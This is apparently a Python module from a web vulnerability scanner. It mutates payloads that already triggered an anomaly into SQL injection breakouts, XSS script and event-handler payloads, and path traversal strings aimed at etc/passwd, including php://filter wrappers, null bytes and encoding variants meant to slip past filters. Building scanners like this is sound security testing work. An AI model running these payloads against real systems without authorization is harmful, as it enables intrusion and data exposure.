"""Phase 5 mutation engine.

Rule-based (NOT machine learning) payload mutation seeded from the exact
static payload that already triggered an anomaly for a given target+module.
The idea: a payload that already got SOME reaction is a far better starting
point than a generic guess - a small set of targeted variants around it
is more likely to confirm/strengthen the finding (and sometimes slip past
a light filter) than throwing an unrelated fixed list at it.

This is the "mutate-first" half of the pipeline; callers fall back to the
generic context-aware generators in generator.py when no seed is available
or the mutations don't turn up anything new.
"""
import random
import string
from typing import List, Optional

from payloads.encoder import encode_payload_list

_MAX_SQLI_VARIANTS = 40
_MAX_LFI_VARIANTS = 20


def _rand_marker(n: int = 6) -> str:
    return "".join(random.choices(string.ascii_lowercase, k=n))


def _numeric_context_seeds(seed: str) -> List[str]:
    """Return non-empty numeric-string breakouts for a quote-context seed.

    A seed such as ``' OR ...`` becomes ``1' OR ...`` (and the equivalent
    parenthesized/double-quote forms).  This is deliberately additive: the
    original quote-only seed remains in the mutation set for other SQL
    contexts, while numeric-string forms avoid a false short-circuit from
    ``'' AND ...`` on DVWA-style queries.
    """
    if seed.startswith("')"):
        tail = seed[2:]
    elif seed.startswith("'"):
        tail = seed[1:]
    elif seed.startswith('")'):
        tail = seed[2:]
    elif seed.startswith('"'):
        tail = seed[1:]
    else:
        return []
    return [prefix + tail for prefix in ("1'", "1')", '1"', '1")')]


def mutate_sqli(seed: str) -> List[str]:
    """Wrap the seed in context-breaking prefixes/suffixes.

    If the seed already uses a quote character, prioritize string-context
    breakouts (`'`, `"`, `')`, `")`, ...); if it doesn't, prioritize
    numeric/parenthesis-context breakouts (`)`, `))`, ...) instead of
    blindly trying every combination.
    """
    has_quote = "'" in seed or '"' in seed
    if has_quote:
        prefixes = ["", ")", "')", "')) ", '")', '")) ', "'))", '"))']
    else:
        prefixes = ["", ")", "))", ")))"]
    suffixes = ["-- -", "#", "/*", ";%00", ""]

    variants = []
    # Put the numeric-string family first so the existing per-round cap keeps
    # these high-value context variants without increasing seed explosion.
    for numeric_seed in _numeric_context_seeds(seed):
        for suf in suffixes:
            variants.append(f"{numeric_seed}{suf}")
    for pre in prefixes:
        for suf in suffixes:
            variants.append(f"{pre}{seed}{suf}")

    seen = set()
    out = []
    for v in variants:
        if v not in seen:
            seen.add(v)
            out.append(v)
    # Apply the same four-mode URL encoding layer used by static and generic
    # dynamic payloads.  This is deliberately after mutation so every exact
    # feedback-derived seed gets all bypass representations.
    return encode_payload_list(out[:_MAX_SQLI_VARIANTS])


def infer_xss_context(body: str, reflected_value: str) -> str:
    """Crude but useful heuristic: look at what immediately surrounds the
    reflected seed in the STATIC response body to guess whether it landed
    inside an HTML attribute, inside an existing <script> block, or in
    plain HTML text - so the dynamic mutation can target that exact spot
    instead of guessing blindly."""
    idx = body.find(reflected_value)
    if idx == -1:
        return "text"

    before = body[max(0, idx - 60):idx]
    before_stripped = before.rstrip()

    if before_stripped.endswith('="') or before_stripped.endswith("='"):
        return "attribute"

    # Were we opened inside a <script> block that hasn't closed yet?
    script_open = before.lower().rfind("<script")
    script_close = before.lower().rfind("</script")
    if script_open != -1 and script_open > script_close:
        return "script"

    return "text"


def mutate_xss(seed: str, context_hint: Optional[str] = None) -> List[str]:
    marker = _rand_marker()
    variants = []

    if context_hint == "attribute":
        variants += [
            f'"><script>alert(\'{marker}\')</script>',
            f"'><script>alert('{marker}')</script>",
            f'" onmouseover=alert(\'{marker}\') x="',
            f"' onmouseover=alert('{marker}') x='",
            f'" autofocus onfocus=alert(\'{marker}\') x="',
        ]
    elif context_hint == "script":
        variants += [
            f"';alert('{marker}');//",
            f'";alert("{marker}");//',
            f"</script><script>alert('{marker}')</script>",
        ]
    else:  # plain text / unknown context
        variants += [
            f"<script>alert('{marker}')</script>",
            f"<img src=x onerror=alert('{marker}')>",
            f"<svg onload=alert('{marker}')>",
        ]

    # Light variants directly on the seed itself (comment-terminate it,
    # in case the only thing missing was closing out trailing markup).
    variants.append(seed + "<!--")
    variants.append(seed + "//")

    seen = set()
    out = []
    for v in variants:
        if v not in seen:
            seen.add(v)
            out.append(v)
    return encode_payload_list(out)


def mutate_lfi(seed: str) -> List[str]:
    """Vary traversal depth around whatever depth the seed used, add
    null-byte/encoding variants, and try alternate stream wrappers against
    the SAME confirmed-accessible target instead of guessing new filenames.

    v3.5 fix: this used to ALWAYS regenerate depth variants as bare "../"
    strings, even when the seed was wrapper-style
    (`php://filter/.../resource=../../../etc/passwd`) or used the
    "....//" obfuscation style - silently discarding that "shell" and
    reverting to plain traversal. Now the shell is detected and preserved:
    only the depth number inside it changes.
    """
    variants = [seed]

    if "php://filter" in seed and "resource=" in seed:
        # Wrapper-style seed: vary the depth INSIDE resource=..., keeping
        # the php://filter/...resource= prefix intact. Per the user's
        # request, this gets a WIDE sweep (depth 1-10), not just +/-2,
        # since the wrapper's own traversal depth was never varied at all
        # before this fix.
        prefix, _, resource_path = seed.partition("resource=")
        prefix = prefix + "resource="
        if "....//" in resource_path:
            shell = "....//"
        else:
            shell = "../"
        current_depth = resource_path.count(shell)
        for d in range(1, 11):
            if d != current_depth:
                variants.append(prefix + (shell * d) + "etc/passwd")

    elif "....//" in seed:
        # "...." obfuscated traversal (standalone, not wrapper-based): mirror
        # the same +/-2 window already used for plain "../" below, just
        # keeping the "....//" shell instead of reverting to "../".
        depth = seed.count("....//")
        for d in range(max(1, depth - 2), depth + 3):
            if d != depth:
                variants.append(("....//" * d) + "etc/passwd")

    else:
        depth = seed.count("../")
        if depth:
            for d in range(max(1, depth - 2), depth + 3):
                if d != depth:
                    variants.append(("../" * d) + "etc/passwd")

    variants.append(seed + "%00")
    if "../" in seed and "resource=" not in seed:
        variants.append(seed.replace("../", "..%2f"))
        variants.append(seed.replace("../", "....//"))
        variants.append(seed.replace("../", "..%252f"))

    if "php://filter" not in seed and "etc/passwd" not in seed and "win.ini" not in seed:
        variants.append("php://filter/convert.base64-encode/resource=" + seed.lstrip("/"))

    seen = set()
    out = []
    for v in variants:
        if v not in seen:
            seen.add(v)
            out.append(v)
    return encode_payload_list(out[:_MAX_LFI_VARIANTS])
